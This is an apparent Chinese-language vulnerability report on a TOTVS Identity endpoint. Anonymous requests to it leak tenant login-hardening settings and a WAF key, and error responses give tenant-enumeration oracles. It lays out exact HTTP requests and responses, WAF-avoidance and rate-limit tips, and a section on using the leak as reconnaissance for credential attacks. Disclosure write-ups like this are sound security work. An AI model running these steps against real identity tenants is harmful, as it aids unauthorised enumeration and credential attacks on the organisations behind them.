# TOTVS Identity /api/core/v1/companies/{subdomain}/limited 匿名租户配置泄露 + 租户存在性 oracle

> 本条合并同一端点、同一目标的两条已验证发现（finding 1714 + finding 1717）。定位：登录 SPA 设计上会在登录前匿名调用的配置接口，因此按「信息暴露 / 安全态势泄露」定级，而非鉴权绕过；价值在于暴露登录加固状态、WAF 集成键与可枚举的租户面。

## 0. 指纹与前置

- 目标为 TOTVS/Fluig 系身份平台：源站 host 常见 `<tenant>.customerfi.com` / `<tenant>.fluigidentity.com`；路径族 `/api/core/v1/*`、`/api/auth/v1/*`、`/cloudpass/*`。
- 边缘为 CloudFront：响应头有 `via: …cloudfront.net`、`x-amz-cf-id`、`x-idm-task-id`。
- 零账号、零 Cookie、零 Token；只读 GET（self-register 仅用自有测试值发最小 POST）。
- 必须用纯浏览器完整 UA；UA 带 `sec-test` 之类测试后缀会被 AWS WAF 回 403（约 919B 错误页）——最常见假阴性来源。
- 本机挂代理出现假 200/假 404 时，用 `curl --noproxy '*'` 或 `requests(trust_env=False)` 复测；限速 ≥3~5s。

## 1. 匿名读取租户安全配置（核心）

```http
GET /api/core/v1/companies/<TENANT_HOST>/limited HTTP/2
Host: <IDM_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Accept-Language: pt-BR,pt;q=0.9,en;q=0.8
```

```http
HTTP/2 200
content-type: application/json
content-length: 928
via: <hash>.cloudfront.net (CloudFront)
x-idm-task-id: <32hex>
cache-control: no-store

{
  "subdomain": "<TENANT_HOST>",
  "name": "<TENANT>",
  "allowedDomains": [],
  "captchaEnabled": false,
  "allowUsersLoginWithPersonalPassword": true,
  "sameSiteControlType": "Lax",
  "wafApiKey": "<REDACTED>",
  "hideLoginIdentity": false,
  "selfRegistrationAllowed": false
}
```

判读：
- `captchaEnabled=false` + `allowUsersLoginWithPersonalPassword=true` → 登录/口令校验链在无验证码前置拦截的条件下可达（是否可利用仍取决于锁定/限速/风控，不要据此直接爆破）。
- `wafApiKey` 是前端渲染 AWS WAF captcha 用的集成键（可换取合法 WAF token），正文脱敏。
- `allowedDomains=[]` + `selfRegistrationAllowed=false` → 自注册被策略关闭（与第 3 步互证）。

## 2. 租户存在性 oracle（limited）

```http
GET /api/core/v1/companies/<RANDOM_SEC_TEST>.invalid/limited HTTP/2
```

```http
HTTP/1.1 400
content-length: 248

{"code":"IDM_COMPANY_0005","message":"Company not found",
 "detailedMessage":"Not found company with subdomain or company Id <输入原样回显>",
 "helpUrl":"http://tdn.totvs.com/display/fluig/CompanyException#CompanyException-IDM_COMPANY_0005"}
```

判据：`200`（真实租户）vs `400 IDM_COMPANY_0005`（不存在）＝ 匿名可枚举该公司子域；报错还会原样回显输入值。

同族旁证：

```http
GET /api/core/v1/companies/<TENANT_HOST>/is-allowed HTTP/2
→ 200，body 仅 4B：true
```

## 3. 第二个 oracle：self-register 报错分层

```http
POST /api/core/v1/users/self-register HTTP/2
Host: <IDM_HOST>
Content-Type: application/json
Origin: https://<IDM_HOST>
Referer: https://<IDM_HOST>/ui/

{"email":"<自有测试邮箱>@example.com","firstName":"Sec","lastName":"Test","companySubdomain":"<TENANT_HOST>"}
```

```http
HTTP/2 403, 230B
{"code":"IDM_BASE_0004","message":"Logged user don't have access to the resource!",
 "detailedMessage":"Email domain '<mail域>' is not allowed in this company. Allowed domains: []"}
```

- `403 IDM_BASE_0004` = 公司存在（已进入邮件域白名单业务校验）；
- `400 IDM_COMPANY_0005` = 公司不存在（实测把 `companySubdomain` 改为首标签或随机 `.invalid` 即回此码）。

两者构成第二个匿名租户 oracle，并与第 1 步的 `allowedDomains=[]` / `selfRegistrationAllowed=false` 互证：自注册被策略关闭，非鉴权壳。

> `companySubdomain` 传完整 hostname（本例 `<tenant>.<vendor-host>`）；只传首标签会 `IDM_COMPANY_0005`。

## 4. 关联验证「无 captcha 前置」（只发随机凭据）

```http
POST /api/auth/v1/login HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Origin: https://<IDM_HOST>

grant_type=password&username=<随机>@example.com&password=<随机>&domain=<TENANT_HOST>
```

```http
HTTP/1.1 401
{"code":"IDM_OAUTH_0002","message":"Not authorized","detailedMessage":"Credentials are invalid"}
```

```http
POST /api/auth/v1/token
grant_type=password&client_id=<public client>&...
→ 401 {"code":"IDM_OAUTH_0009","message":"Authentication failed"}
```

判据：请求直接进入业务层凭据判定，未被验证码/captcha 页前置拦截 —— 与 `captchaEnabled=false` 一致。**未做任何口令喷洒/爆破。**

## 5. 阴性对照（排除 catch-all）

```http
POST /api/core/v1/users/zzz-<rand>  {}   → HTTP/2 404, 43B  {"code":404,"message":"HTTP 404 Not Found"}
GET  /api/core/v1/users/self-register    → HTTP/2 405, 52B  Allow: POST,OPTIONS
```

兄弟路径/方法分层明确，证明命中真实路由。

## 6. 判据汇总

| 步骤 | 硬指标 |
|---|---|
| 1 | 200 + JSON 含 `subdomain/captchaEnabled/allowUsersLoginWithPersonalPassword/wafApiKey` + `x-idm-task-id` |
| 2 | 随机租户 → 400 `IDM_COMPANY_0005` 且回显输入；真实租户 → 200 |
| 3 | self-register 完整 host → 403 `IDM_BASE_0004`；首标签/随机 → 400 `IDM_COMPANY_0005` |
| 4 | login/token 随机凭据 → 401 `IDM_OAUTH_0002`/`IDM_OAUTH_0009`（非 captcha 页） |
| 5 | 随机兄弟路径 404/43B、GET self-register 405/52B |

## 7. 影响与利用方向

- 匿名读取目标身份枢纽的登录加固姿态与 WAF 集成键，显著降低对 `/api/auth/v1/*` 做凭据攻击的侦察成本（知道无 captcha、允许个人口令登录、WAF key 可换 token）。
- 两个 oracle（limited 400/200、self-register 403/400）可匿名枚举该身份枢纽上已注册的公司子域。
- 后续可结合同族 other endpoints（social-login providers 的 OIDC 配置泄露）拼出完整 SSO 拓扑。

## 8. 失败常见原因

| 现象 | 原因 |
|---|---|
| 403 + 919B | UA 被 AWS WAF 命中 → 换纯浏览器 UA |
| 200 但非 JSON / 缺 subdomain | 打到代理页或镜像 → 真直连，核对 Host/SNI |
| 400 IDM_COMPANY_0005 但确认租户存在 | subdomain 传法不对（要完整 hostname / 注册域名形式） |
| 429 / 5xx | 边缘限速 → 降频到 ≥3~5s/发 |

## 9. 脱敏

`wafApiKey`、实际租户名、邮箱、内部 IdP 值一律以 `<REDACTED>` / `<TENANT>` 占位。复现时使用自有测试邮箱与随机值，禁止对生产身份面做口令爆破。